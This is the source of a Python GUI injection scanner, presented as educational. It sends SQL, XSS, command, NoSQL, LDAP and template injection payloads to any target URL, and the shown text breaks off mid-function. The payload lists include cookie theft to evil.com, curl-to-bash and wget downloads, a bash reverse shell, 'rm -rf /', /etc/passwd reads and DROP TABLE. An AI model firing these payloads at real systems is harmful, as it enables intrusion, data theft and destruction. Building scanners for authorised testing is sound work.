

#!/usr/bin/env python3
"""
Code Injection Analysis Tool (CIAT)
Advanced Educational Tool for Code Injection Vulnerability Analysis

Current Date and Time (UTC - YYYY-MM-DD HH:MM:SS formatted): 2025-06-25 16:08:31
Current User's Login: Aayush Shrestha

Purpose: Discover and analyze code injection vulnerabilities in applications
Educational tool for cybersecurity learning and vulnerability assessment
"""

import tkinter as tk
from tkinter import ttk, filedialog, messagebox, scrolledtext
import customtkinter as ctk
import subprocess
import threading
import re
import os
import sys
from datetime import datetime, UTC
import shutil
import sqlite3
import requests
import json
from PIL import Image, ImageTk
from reportlab.lib.pagesizes import letter, A4
from reportlab.platypus import SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle
from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
from reportlab.lib.units import inch
from reportlab.lib import colors
import time
import urllib.parse
import html

class CodeInjectionAnalyzer:
    """
    Main Code Injection Analysis Tool Class
    
    Why?
    - Reduce attack surface by identifying vulnerabilities
    - Monitor applications for injection points
    - Find vulnerable endpoints and parameters
    - Safeguard applications through proactive testing
    - Future of cybersecurity depends on automated vulnerability detection
    
    Like Radar:
    - No radar, no finds - without scanning, vulnerabilities remain hidden
    - What it does: Sends test payloads, listens for responses
    - Identifies injection points through systematic probing
    
    Aim: User-friendly tool for basic and advanced injection analysis
    
    Objective:
    - Efficient vulnerability detection
    - Implementation of threads for concurrent scanning
    - Secure and ethical testing methodology
    - Accuracy priority in vulnerability identification
    """
    
    def __init__(self):
        self.setup_gui()
        self.setup_database()
        self.current_scan = None
        self.scan_results = []
        self.is_scanning = False
        
        # Setup payload databases
        self.setup_payloads()
        
        print(f"[{datetime.now(UTC).strftime('%Y-%m-%d %H:%M:%S')}] Code Injection Analyzer initialized by {os.getenv('USER', 'Aayush Shrestha')}")
        
    def setup_payloads(self):
        """Setup payload databases for different injection types"""
        # Injection payloads database
        self.sql_payloads = [
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "' UNION SELECT NULL --",
            "'; DROP TABLE users; --",
            "' AND 1=1 --",
            "' AND 1=2 --",
            "admin'--",
            "admin'/*",
            "' OR 1=1#",
            "' OR 'a'='a",
            "') OR ('1'='1",
            "1' OR '1'='1",
            "' UNION ALL SELECT NULL,NULL,NULL --"
        ]
        
        # Extended SQL payloads
        self.sql_payloads_extended = self.sql_payloads + [
            "1'; SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20 FROM users; --",
            "' OR (SELECT COUNT(*) FROM users) > 0 --",
            "'; WAITFOR DELAY '0:0:5' --",
            "' OR 1=CONVERT(int,(SELECT @@version)) --",
            "' UNION SELECT SLEEP(5) --",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a) --",
            "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT @@version), 0x7e)) --"
        ]
        
        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "<iframe src=javascript:alert('XSS')>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<select onfocus=alert('XSS') autofocus>",
            "<textarea onfocus=alert('XSS') autofocus>",
            "<keygen onfocus=alert('XSS') autofocus>",
            "<video><source onerror=alert('XSS')>",
            "<details open ontoggle=alert('XSS')>"
        ]
        
        # Extended XSS payloads
        self.xss_payloads_extended = self.xss_payloads + [
            "<script>fetch('https://evil.com?cookie='+document.cookie)</script>",
            "<div onmouseover=\"alert('XSS')\">Hover me</div>",
            "<a href=\"javascript:alert('XSS')\">Click me</a>",
            "<img src=\"x\" onerror=\"(function(){alert('XSS')})()\" />",
            "<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>",
            "<marquee onstart=alert('XSS')>XSS</marquee>",
            "<isindex onmouseover=\"alert('XSS')\" />",
            "<form><button formaction=\"javascript:alert('XSS')\">Click</button>",
            "<math><maction actiontype=\"statusline#\" xlink:href=\"javascript:alert('XSS')\">Click</maction></math>"
        ]
        
        self.cmd_payloads = [
            "; ls -la",
            "| whoami",
            "&& cat /etc/passwd",
            "; cat /etc/passwd",
            "| ls -la",
            "&& dir",
            "; dir",
            "| dir",
            "`whoami`",
            "$(whoami)",
            "; ping -c 4 127.0.0.1",
            "| ping -n 4 127.0.0.1"
        ]
        
        # Extended Command Injection payloads
        self.cmd_payloads_extended = self.cmd_payloads + [
            "$(curl http://evil.com/shell.sh | bash)",
            "; echo 'payload' > /tmp/exploit",
            "& systeminfo",
            "| net user",
            "; powershell -c \"Get-Process\"",
            "; netstat -an",
            "$({wget,-O,/tmp/shell,http://evil.com/shell})",
            "; bash -i >& /dev/tcp/evil.com/4444 0>&1",
            "; rm -rf /",
            "| type C:\\Windows\\win.ini",
            "; find / -name \"*.conf\""
        ]
        
        # NoSQL Injection payloads
        self.nosql_payloads = [
            "' || 1==1//",
            "', $where: '1 == 1",
            "$gt: ''",
            "1, \"$gt\": 0 }",
            "{ $ne: 1 }",
            "', $or: [ {}, { 'a':'a",
            "'; return true; var a='",
            "db.injection.insert({success:1});",
            "db.injection.find({$where: function() { return true; }});",
            "{$where: \"this.password && this.password.match(/.*/)\"}"
        ]
        
        # LDAP Injection payloads
        self.ldap_payloads = [
            "*)(|(objectClass=*",
            "*)(uid=*)(|(uid=*",
            "admin))(|(password=*",
            "*)(uid=*))(|(uid=*",
            "*))%00",
            "admin)(&)",
            "admin)(password=*)(|",
            "*)(&(objectClass=*)(objectClass=*",
            "*)(objectClass=*))(|(objectClass=*",
            "*)(!(objectClass=*))"
        ]
        
        # Template Injection payloads
        self.template_payloads = [
            "{{7*7}}",
            "${7*7}",
            "<%= 7*7 %>",
            "#{7*7}",
            "${{7*7}}",
            "{{config}}",
            "{{self}}",
            "{{dump(app)}}",
            "{{config.items()}}",
            "{{request.environ}}"
        ]
        
        # All payloads in a dict for easy access
        self.all_payloads = {
            "SQL": self.sql_payloads,
            "SQL (Extended)": self.sql_payloads_extended,
            "XSS": self.xss_payloads,
            "XSS (Extended)": self.xss_payloads_extended,
            "CMD": self.cmd_payloads,
            "CMD (Extended)": self.cmd_payloads_extended,
            "NoSQL": self.nosql_payloads,
            "LDAP": self.ldap_payloads,
            "Template": self.template_payloads
        }
        
        # Custom payloads (empty by default, to be filled by user)
        self.custom_payloads = []

    def setup_gui(self):
        """
        Features of GUI:
        - Beginner-friendly interface
        - Easy GUI for easy use
        - Error handling with user feedback
        - Report generation in PDF
        - Real-time output display
        - Background scanning capabilities
        """
        print("DEBUG: Setting up GUI...")
        
        # Set appearance mode and color theme
        ctk.set_appearance_mode("dark")
        ctk.set_default_color_theme("blue")
        
        # Main window
        print("DEBUG: Creating main window")
        self.root = ctk.CTk()
        self.root.title("Code Injection Analysis Tool (CIAT) - Aayush Shrestha")
        self.root.geometry("1200x800")
        print("DEBUG: Window created with geometry 1200x800")
        # Remove iconify/deiconify which might be causing issues
        print("DEBUG: Window should be visible")
        
        # Create main frame
        self.main_frame = ctk.CTkFrame(self.root)
        self.main_frame.pack(fill="both", expand=True, padx=20, pady=20)
        
        # Header
        self.header_frame = ctk.CTkFrame(self.main_frame)
        self.header_frame.pack(fill="x", padx=10, pady=10)
        
        self.title_label = ctk.CTkLabel(
            self.header_frame, 
            text="🛡️ Code Injection Analysis Tool (CIAT)",
            font=ctk.CTkFont(size=24, weight="bold")
        )
        self.title_label.pack(pady=10)
        
        self.subtitle_label = ctk.CTkLabel(
            self.header_frame,
            text=f"Current User: Aayush Shrestha | UTC Time: {datetime.now(UTC).strftime('%Y-%m-%d %H:%M:%S')}",
            font=ctk.CTkFont(size=12)
        )
        self.subtitle_label.pack()
        
        # Create notebook for tabs
        self.notebook = ttk.Notebook(self.main_frame)
        self.notebook.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Create tabs
        self.create_scan_tab()
        self.create_results_tab()
        self.create_reports_tab()
        self.create_settings_tab()
        
        # Status bar
        self.status_frame = ctk.CTkFrame(self.main_frame)
        self.status_frame.pack(fill="x", padx=10, pady=(0, 10))
        
        self.status_label = ctk.CTkLabel(
            self.status_frame,
            text="Ready to scan | Select target and scan type",
            font=ctk.CTkFont(size=11)
        )
        self.status_label.pack(side="left", padx=10, pady=5)
        
        self.progress_bar = ctk.CTkProgressBar(self.status_frame)
        self.progress_bar.pack(side="right", padx=10, pady=5)
        self.progress_bar.set(0)

    def create_scan_tab(self):
        """Create the main scanning interface tab"""
        scan_frame = ctk.CTkFrame(self.notebook)
        self.notebook.add(scan_frame, text="🔍 Vulnerability Scan")
        
        # Input section
        input_frame = ctk.CTkFrame(scan_frame)
        input_frame.pack(fill="x", padx=20, pady=20)
        
        ctk.CTkLabel(input_frame, text="Target Configuration", font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)
        
        # Target URL/IP input
        url_frame = ctk.CTkFrame(input_frame)
        url_frame.pack(fill="x", padx=10, pady=5)
        
        ctk.CTkLabel(url_frame, text="Target URL/IP:").pack(side="left", padx=5)
        self.url_entry = ctk.CTkEntry(url_frame, placeholder_text="http://example.com or 192.168.1.1", width=400)
        self.url_entry.pack(side="left", padx=5, expand=True, fill="x")
        
        # Scan type selection
        scan_type_frame = ctk.CTkFrame(input_frame)
        scan_type_frame.pack(fill="x", padx=10, pady=5)
        
        ctk.CTkLabel(scan_type_frame, text="Scan Type:").pack(side="left", padx=5)
        self.scan_type = ctk.CTkOptionMenu(
            scan_type_frame,
            values=["Quick Scan", "Full Scan", "Custom Scan"],
            command=self.update_payload_selection
        )
        self.scan_type.pack(side="left", padx=5)
        
        # Payload selection frame
        self.payload_frame = ctk.CTkFrame(input_frame)
        self.payload_frame.pack(fill="x", padx=10, pady=5)
        
        # Available payloads (initially hidden, shown when Custom Scan is selected)
        self.payload_label = ctk.CTkLabel(self.payload_frame, text="Select Payloads:")
        self.payload_label.pack(side="left", padx=5)
        
        # Create a frame for checkboxes
        self.checkbox_frame = ctk.CTkFrame(self.payload_frame)
        self.checkbox_frame.pack(side="left", fill="x", expand=True, padx=5)
        
        # Payload checkboxes (will be populated in update_payload_selection)
        self.payload_vars = {}
        self.payload_checkboxes = {}
        
        # Custom payloads button
        self.custom_payloads_button = ctk.CTkButton(
            self.payload_frame,
            text="Manage Custom Payloads",
            command=self.open_custom_payloads_dialog,
            height=28
        )
        self.custom_payloads_button.pack(side="right", padx=5)
        
        # Initially update payload selection UI
        self.update_payload_selection(self.scan_type.get())
        
        # Parameters input
        params_frame = ctk.CTkFrame(input_frame)
        params_frame.pack(fill="x", padx=10, pady=5)
        
        ctk.CTkLabel(params_frame, text="Parameters (comma-separated):").pack(side="left", padx=5)
        self.params_entry = ctk.CTkEntry(params_frame, placeholder_text="id,name,search,q", width=300)
        self.params_entry.pack(side="left", padx=5, expand=True, fill="x")
        
        # Control buttons
        control_frame = ctk.CTkFrame(scan_frame)
        control_frame.pack(fill="x", padx=20, pady=10)
        
        self.start_button = ctk.CTkButton(
            control_frame,
            text="🚀 Start Scan",
            command=self.start_scan,
            font=ctk.CTkFont(size=14, weight="bold"),
            height=40
        )
        self.start_button.pack(side="left", padx=10)
        
        self.stop_button = ctk.CTkButton(
            control_frame,
            text="⏹️ Stop Scan",
            command=self.stop_scan,
            state="disabled",
            height=40
        )
        self.stop_button.pack(side="left", padx=10)
        
        self.clear_button = ctk.CTkButton(
            control_frame,
            text="🗑️ Clear Results",
            command=self.clear_results,
            height=40
        )
        self.clear_button.pack(side="left", padx=10)
        
        # Real-time output
        output_frame = ctk.CTkFrame(scan_frame)
        output_frame.pack(fill="both", expand=True, padx=20, pady=20)
        
        ctk.CTkLabel(output_frame, text="Real-time Scan Output", font=ctk.CTkFont(size=14, weight="bold")).pack(pady=5)
        
        self.output_text = ctk.CTkTextbox(output_frame, height=300)
        self.output_text.pack(fill="both", expand=True, padx=10, pady=10)

    def create_results_tab(self):
        """Create results display tab"""
        results_frame = ctk.CTkFrame(self.notebook)
        self.notebook.add(results_frame, text="📊 Results")
        
        # Results summary
        summary_frame = ctk.CTkFrame(results_frame)
        summary_frame.pack(fill="x", padx=20, pady=20)
        
        ctk.CTkLabel(summary_frame, text="Vulnerability Summary", font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)
        
        # Stats frame
        stats_frame = ctk.CTkFrame(summary_frame)
        stats_frame.pack(fill="x", padx=10, pady=10)
        
        self.stats_labels = {}
        stats = ["Total Tests", "Vulnerabilities Found", "Critical", "High", "Medium", "Low"]
        for i, stat in enumerate(stats):
            frame = ctk.CTkFrame(stats_frame)
            frame.pack(side="left", padx=5, pady=5, expand=True, fill="x")
            
            ctk.CTkLabel(frame, text=stat, font=ctk.CTkFont(size=10)).pack()
            self.stats_labels[stat] = ctk.CTkLabel(frame, text="0", font=ctk.CTkFont(size=14, weight="bold"))
            self.stats_labels[stat].pack()
        
        # Detailed results
        details_frame = ctk.CTkFrame(results_frame)
        details_frame.pack(fill="both", expand=True, padx=20, pady=20)
        
        ctk.CTkLabel(details_frame, text="Detailed Results", font=ctk.CTkFont(size=14, weight="bold")).pack(pady=5)
        
        # Results tree
        self.results_tree = ttk.Treeview(details_frame, columns=("Type", "Parameter", "Payload", "Response", "Risk"), show="headings")
        self.results_tree.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Configure columns
        for col in ["Type", "Parameter", "Payload", "Response", "Risk"]:
            self.results_tree.heading(col, text=col)
            self.results_tree.column(col, width=150)

    def create_reports_tab(self):
        """Create reports generation tab"""
        reports_frame = ctk.CTkFrame(self.notebook)
        self.notebook.add(reports_frame, text="📄 Reports")
        
        # Report options
        options_frame = ctk.CTkFrame(reports_frame)
        options_frame.pack(fill="x", padx=20, pady=20)
        
        ctk.CTkLabel(options_frame, text="Report Generation", font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)
        
        # Report format
        format_frame = ctk.CTkFrame(options_frame)
        format_frame.pack(fill="x", padx=10, pady=5)
        
        ctk.CTkLabel(format_frame, text="Report Format:").pack(side="left", padx=5)
        self.report_format = ctk.CTkOptionMenu(format_frame, values=["PDF", "HTML", "JSON", "CSV"])
        self.report_format.pack(side="left", padx=5)
        
        # Generate button
        self.generate_report_button = ctk.CTkButton(
            options_frame,
            text="📄 Generate Report",
            command=self.generate_report,
            font=ctk.CTkFont(size=14, weight="bold"),
            height=40
        )
        self.generate_report_button.pack(pady=20)
        
        # Report preview
        preview_frame = ctk.CTkFrame(reports_frame)
        preview_frame.pack(fill="both", expand=True, padx=20, pady=20)
        
        ctk.CTkLabel(preview_frame, text="Report Preview", font=ctk.CTkFont(size=14, weight="bold")).pack(pady=5)
        
        self.report_preview = ctk.CTkTextbox(preview_frame)
        self.report_preview.pack(fill="both", expand=True, padx=10, pady=10)

    def create_settings_tab(self):
        """Create settings and configuration tab"""
        settings_frame = ctk.CTkFrame(self.notebook)
        self.notebook.add(settings_frame, text="⚙️ Settings")
        
        # Scan settings
        scan_settings_frame = ctk.CTkFrame(settings_frame)
        scan_settings_frame.pack(fill="x", padx=20, pady=20)
        
        ctk.CTkLabel(scan_settings_frame, text="Scan Configuration", font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)
        
        # Timeout setting
        timeout_frame = ctk.CTkFrame(scan_settings_frame)
        timeout_frame.pack(fill="x", padx=10, pady=5)
        
        ctk.CTkLabel(timeout_frame, text="Request Timeout (seconds):").pack(side="left", padx=5)
        self.timeout_var = tk.StringVar(value="10")
        self.timeout_entry = ctk.CTkEntry(timeout_frame, textvariable=self.timeout_var, width=100)
        self.timeout_entry.pack(side="left", padx=5)
        
        # Threads setting
        threads_frame = ctk.CTkFrame(scan_settings_frame)
        threads_frame.pack(fill="x", padx=10, pady=5)
        
        ctk.CTkLabel(threads_frame, text="Concurrent Threads:").pack(side="left", padx=5)
        self.threads_var = tk.StringVar(value="5")
        self.threads_entry = ctk.CTkEntry(threads_frame, textvariable=self.threads_var, width=100)
        self.threads_entry.pack(side="left", padx=5)
        
        # User Agent setting
        ua_frame = ctk.CTkFrame(scan_settings_frame)
        ua_frame.pack(fill="x", padx=10, pady=5)
        
        ctk.CTkLabel(ua_frame, text="User Agent:").pack(side="left", padx=5)
        self.user_agent_var = tk.StringVar(value="CIAT/1.0 (Code Injection Analysis Tool)")
        self.user_agent_entry = ctk.CTkEntry(ua_frame, textvariable=self.user_agent_var, width=400)
        self.user_agent_entry.pack(side="left", padx=5, expand=True, fill="x")

    def setup_database(self):
        """Setup SQLite database for storing scan results"""
        self.db_path = "ciat_results.db"
        self.conn = sqlite3.connect(self.db_path)
        
        cursor = self.conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS scan_results (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp TEXT,
                target TEXT,
                scan_type TEXT,
                vulnerability_type TEXT,
                parameter TEXT,
                payload TEXT,
                response_code INTEGER,
                response_body TEXT,
                risk_level TEXT,
                details TEXT
            )
        ''')
        self.conn.commit()

    def log_output(self, message):
        """Log message to real-time output"""
        timestamp = datetime.now(UTC).strftime('%H:%M:%S')
        formatted_message = f"[{timestamp}] {message}\n"
        
        self.output_text.insert("end", formatted_message)
        self.output_text.see("end")
        self.root.update_idletasks()

    def update_status(self, message):
        """Update status bar"""
        self.status_label.configure(text=message)
        self.root.update_idletasks()

    def start_scan(self):
        """
        How it works:
        1. Start
        2. User input validation
        3. Enter IP/URL
        4. Prepare scan command/payloads
        5. Select scan type
        6. Start scan
        7. Run in background with threads
        8. Find results
        9. Can be exported in PDF to view results
        """
        
        if self.is_scanning:
            messagebox.showwarning("Warning", "Scan already in progress!")
            return
        
        # Validate input
        target = self.url_entry.get().strip()
        if not target:
            messagebox.showerror("Error", "Please enter a target URL or IP address!")
            return
        
        # Validate URL format
        if not self.validate_target(target):
            messagebox.showerror("Error", "Invalid target format! Use http://example.com or IP address")
            return
        
        # Start scanning
        self.is_scanning = True
        self.start_button.configure(state="disabled")
        self.stop_button.configure(state="normal")
        
        # Clear previous results
        self.scan_results = []
        self.output_text.delete("1.0", "end")
        
        # Start scan in background thread
        scan_thread = threading.Thread(target=self.run_scan, daemon=True)
        scan_thread.start()
        
        self.log_output(f"🚀 Starting {self.scan_type.get()} on {target}")
        self.update_status("Scanning in progress...")

    def update_payload_selection(self, scan_type):
        """Update the payload selection UI based on scan type"""
        # Clear existing checkboxes
        for checkbox in self.payload_checkboxes.values():
            checkbox.destroy()
        self.payload_checkboxes = {}
        self.payload_vars = {}
        
        if scan_type == "Custom Scan":
            # Show the payload selection UI
            self.payload_frame.pack(fill="x", padx=10, pady=5)
            
            # Create a variable and checkbox for each payload type
            row, col = 0, 0
            for payload_type in self.all_payloads.keys():
                var = tk.BooleanVar(value=False)
                self.payload_vars[payload_type] = var
                
                checkbox = ctk.CTkCheckBox(
                    self.checkbox_frame,
                    text=payload_type,
                    variable=var,
                    onvalue=True,
                    offvalue=False
                )
                checkbox.grid(row=row, column=col, padx=5, pady=2, sticky="w")
                self.payload_checkboxes[payload_type] = checkbox
                
                col += 1
                if col > 2:  # 3 checkboxes per row
                    col = 0
                    row += 1
        else:
            # Hide the payload selection UI for non-custom scans
            self.payload_frame.pack_forget()
    
    def validate_target(self, target):
        """Validate target URL or IP format"""
        # Check if it's a URL
        if target.startswith(('http://', 'https://')):
            try:
                from urllib.parse import urlparse
                parsed = urlparse(target)
                return bool(parsed.netloc)
            except:
                return False
        
        # Check if it's an IP address
        ip_pattern = r'^(?:(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)$'
        if re.match(ip_pattern, target):
            return True
        
        # Check if it's a hostname
        hostname_pattern = r'^[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?(\.[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?)*$'
        return bool(re.match(hostname_pattern, target))

    def run_scan(self):
        """Main scanning logic - runs in background thread"""
        try:
            target = self.url_entry.get().strip()
            scan_type = self.scan_type.get()
            parameters = [p.strip() for p in self.params_entry.get().split(',') if p.strip()]
            
            if not parameters:
                parameters = ['id', 'search', 'q', 'name', 'user', 'input', 'data']
            
            # Ensure target is a proper URL
            if not target.startswith(('http://', 'https://')):
                if ':' in target and target.count(':') == 1:
                    # Assume it's host:port
                    target = f"http://{target}"
                elif re.match(r'^\d+\.\d+\.\d+\.\d+$', target):
                    # It's an IP address
                    target = f"http://{target}"
                else:
                    # It's a hostname
                    target = f"http://{target}"
            
            self.log_output(f"🎯 Target: {target}")
            self.log_output(f"📋 Parameters to test: {', '.join(parameters)}")
            
            total_tests = 0
            vulnerabilities_found = 0
            
            # Determine payloads to use based on scan type
            payloads = {}
            
            if scan_type == "Quick Scan":
                # Use basic payloads for quick scan
                payloads = {
                    'SQL': self.sql_payloads[:3],
                    'XSS': self.xss_payloads[:3],
                    'CMD': self.cmd_payloads[:3]
                }
                self.log_output(f"🔍 Quick Scan selected - using basic payloads")
                
            elif scan_type == "Full Scan":
                # Use all built-in payloads for full scan
                payloads = {
                    'SQL': self.sql_payloads,
                    'SQL (Extended)': self.sql_payloads_extended,
                    'XSS': self.xss_payloads,
                    'XSS (Extended)': self.xss_payloads_extended,
                    'CMD': self.cmd_payloads,
                    'CMD (Extended)': self.cmd_payloads_extended,
                    'NoSQL': self.nosql_payloads,
                    'LDAP': self.ldap_payloads,
                    'Template': self.template_payloads
                }
                self.log_output(f"🔍 Full Scan selected - using all payload types")
                
            elif scan_type == "Custom Scan":
                # Use only selected payload types for custom scan
                for payload_type, var in self.payload_vars.items():
                    if var.get():
                        payloads[payload_type] = self.all_payloads[payload_type]
                        self.log_output(f"🔍 Added {payload_type} payloads ({len(self.all_payloads[payload_type])} payloads)")
                
                # Add custom payloads if available
                if self.custom_payloads:
                    payloads['Custom'] = self.custom_payloads
                    self.log_output(f"🔍 Added Custom payloads ({len(self.custom_payloads)} payloads)")
                
                if not payloads:
                    self.log_output(f"⚠️ No payload types selected for Custom Scan. Defaulting to basic payloads.")
                    payloads = {
                        'SQL': self.sql_payloads[:5],
                        'XSS': self.xss_payloads[:5],
                        'CMD': self.cmd_payloads[:5]
                    }
            
            # Calculate total tests for progress
            total_expected = sum(len(payload_list) * len(parameters) for payload_list in payloads.values())
            
            self.log_output(f"📊 Total tests to run: {total_expected}")
            
            # Run tests
            for vuln_type, payload_list in payloads.items():
                if not self.is_scanning:
                    break
                
                self.log_output(f"🔍 Testing {vuln_type} injection...")
                
                for parameter in parameters:
                    if not self.is_scanning:
                        break
                    
                    for payload in payload_list:
                        if not self.is_scanning:
                            break
                        
                        total_tests += 1
                        progress = total_tests / total_expected
                        self.progress_bar.set(progress)
                        
                        # Test the payload
                        result = self.test_payload(target, parameter, payload, vuln_type)
                        
                        if result and result['vulnerable']:
                            vulnerabilities_found += 1
                            self.scan_results.append(result)
                            self.log_output(f"🚨 VULNERABILITY FOUND: {vuln_type} in parameter '{parameter}'")
                        
                        # Small delay to prevent overwhelming the target
                        time.sleep(0.1)
            
            # Scan completed
            self.log_output(f"✅ Scan completed! Found {vulnerabilities_found} vulnerabilities in {total_tests} tests")
            self.update_results_display()
            
        except Exception as e:
            self.log_output(f"❌ Error during scan: {str(e)}")
        finally:
            self.scan_finished()

    def test_payload(self, target, parameter, payload, vuln_type):
        """Test a single payload against a parameter"""
        try:
            timeout = int(self.timeout_var.get())
            user_agent = self.user_agent_var.get()
            
            headers = {
                'User-Agent': user_agent,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
            }
            
            # Prepare URL with payload
            if '?' in target:
                test_url = f"{target}&{parameter}={urllib.parse.quote(payload)}"
            else:
                test_url = f"{target}?{parameter}={urllib.parse.quote(payload)}"
            
            # Make request
            response = requests.get(test_url, headers=headers, timeout=timeout, verify=False)
            
            # Analyze response for vulnerability indicators
            is_vulnerable = self.analyze_response(response, payload, vuln_type)
            
            if is_vulnerable:
                risk_level = self.calculate_risk_level(vuln_type, response)
                
                # Store result in database
                self.store_result(target, parameter, payload, vuln_type, response, risk_level)
                
                return {
                    'vulnerable': True,
                    'type': vuln_type,
                    'parameter': parameter,
                    'payload': payload,
                    'response_code': response.status_code,
                    'response_body': response.text[:500],  # Truncate for display
                    'risk_level': risk_level,
                    'url': test_url
                }
            
            return None
            
        except requests.RequestException as e:
            self.log_output(f"⚠️ Request failed for {parameter}: {str(e)}")
            return None
        except Exception as e:
            self.log_output(f"❌ Error testing {parameter}: {str(e)}")
            return None

    def open_custom_payloads_dialog(self):
        """Open dialog to manage custom payloads"""
        custom_dialog = ctk.CTkToplevel(self.root)
        custom_dialog.title("Manage Custom Payloads")
        custom_dialog.geometry("600x500")
        custom_dialog.transient(self.root)
        custom_dialog.grab_set()
        
        # Main frame
        main_frame = ctk.CTkFrame(custom_dialog)
        main_frame.pack(fill="both", expand=True, padx=20, pady=20)
        
        # Header
        ctk.CTkLabel(main_frame, text="Custom Payloads Manager", 
                     font=ctk.CTkFont(size=18, weight="bold")).pack(pady=10)
        
        # Input frame
        input_frame = ctk.CTkFrame(main_frame)
        input_frame.pack(fill="x", padx=10, pady=10)
        
        # Payload entry
        ctk.CTkLabel(input_frame, text="New Payload:").pack(side="left", padx=5)
        payload_entry = ctk.CTkEntry(input_frame, width=300)
        payload_entry.pack(side="left", padx=5, expand=True, fill="x")
        
        # Add button
        add_button = ctk.CTkButton(
            input_frame,
            text="Add Payload",
            command=lambda: self.add_custom_payload(payload_entry.get(), payload_listbox)
        )
        add_button.pack(side="right", padx=5)
        
        # List frame
        list_frame = ctk.CTkFrame(main_frame)
        list_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Payload listbox
        ctk.CTkLabel(list_frame, text="Current Custom Payloads:").pack(pady=5)
        
        # Custom tkinter doesn't have a listbox, use standard tkinter with a custom style
        payload_listbox = tk.Listbox(list_frame, bg="#2b2b2b", fg="white", 
                                    selectbackground="#1f538d", font=("Arial", 10))
        payload_listbox.pack(fill="both", expand=True, padx=5, pady=5)
        
        # Add existing custom payloads to the listbox
        for payload in self.custom_payloads:
            payload_listbox.insert(tk.END, payload)
        
        # Buttons frame
        buttons_frame = ctk.CTkFrame(main_frame)
        buttons_frame.pack(fill="x", padx=10, pady=10)
        
        # Remove button
        remove_button = ctk.CTkButton(
            buttons_frame,
            text="Remove Selected",
            command=lambda: self.remove_custom_payload(payload_listbox)
        )
        remove_button.pack(side="left", padx=5)
        
        # Import button
        import_button = ctk.CTkButton(
            buttons_frame,
            text="Import from File",
            command=lambda: self.import_custom_payloads(payload_listbox)
        )
        import_button.pack(side="left", padx=5)
        
        # Export button
        export_button = ctk.CTkButton(
            buttons_frame,
            text="Export to File",
            command=lambda: self.export_custom_payloads()
        )
        export_button.pack(side="left", padx=5)
        
        # Close button
        close_button = ctk.CTkButton(
            buttons_frame,
            text="Close",
            command=custom_dialog.destroy
        )
        close_button.pack(side="right", padx=5)
    
    def add_custom_payload(self, payload, listbox):
        """Add a custom payload to the list"""
        if payload.strip():
            self.custom_payloads.append(payload.strip())
            listbox.insert(tk.END, payload.strip())
            self.log_output(f"➕ Added custom payload: {payload.strip()}")
    
    def remove_custom_payload(self, listbox):
        """Remove selected custom payload from the list"""
        selected = listbox.curselection()
        if selected:
            index = selected[0]
            payload = self.custom_payloads[index]
            del self.custom_payloads[index]
            listbox.delete(index)
            self.log_output(f"➖ Removed custom payload: {payload}")
    
    def import_custom_payloads(self, listbox):
        """Import custom payloads from a file"""
        file_path = filedialog.askopenfilename(
            title="Import Custom Payloads",
            filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")]
        )
        if file_path:
            try:
                with open(file_path, 'r', encoding='utf-8') as f:
                    payloads = [line.strip() for line in f.readlines() if line.strip()]
                    for payload in payloads:
                        if payload not in self.custom_payloads:
                            self.custom_payloads.append(payload)
                            listbox.insert(tk.END, payload)
                
                self.log_output(f"📥 Imported {len(payloads)} payloads from {os.path.basename(file_path)}")
                messagebox.showinfo("Import Successful", f"Imported {len(payloads)} payloads")
            except Exception as e:
                messagebox.showerror("Import Error", f"Failed to import payloads: {str(e)}")
    
    def export_custom_payloads(self):
        """Export custom payloads to a file"""
        if not self.custom_payloads:
            messagebox.showwarning("Export Warning", "No custom payloads to export")
            return
            
        file_path = filedialog.asksaveasfilename(
            title="Export Custom Payloads",
            defaultextension=".txt",
            filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")]
        )
        if file_path:
            try:
                with open(file_path, 'w', encoding='utf-8') as f:
                    for payload in self.custom_payloads:
                        f.write(f"{payload}\n")
                
                self.log_output(f"📤 Exported {len(self.custom_payloads)} payloads to {os.path.basename(file_path)}")
                messagebox.showinfo("Export Successful", f"Exported {len(self.custom_payloads)} payloads")
            except Exception as e:
                messagebox.showerror("Export Error", f"Failed to export payloads: {str(e)}")

    def analyze_response(self, response, payload, vuln_type):
        """Analyze HTTP response for vulnerability indicators"""
        response_text = response.text.lower()
        
        if vuln_type == 'SQL':
            # SQL injection indicators
            sql_errors = [
                'sql syntax', 'mysql_fetch', 'ora-', 'microsoft ole db',
                'sqlite_', 'postgresql', 'warning: mysql', 'error in your sql syntax',
                'quoted string not properly terminated', 'unclosed quotation mark',
                'you have an error in your sql syntax'
            ]
            
            for error in sql_errors:
                if error in response_text:
                    return True
            
            # Check for boolean-based indicators
            if "1=1" in payload and response.status_code == 200:
                return True
                
        elif vuln_type == 'XSS':
            # XSS indicators - check if payload is reflected unescaped
            if payload.lower() in response_text:
                # Check if it's properly escaped
                escaped_payload = html.escape(payload).lower()
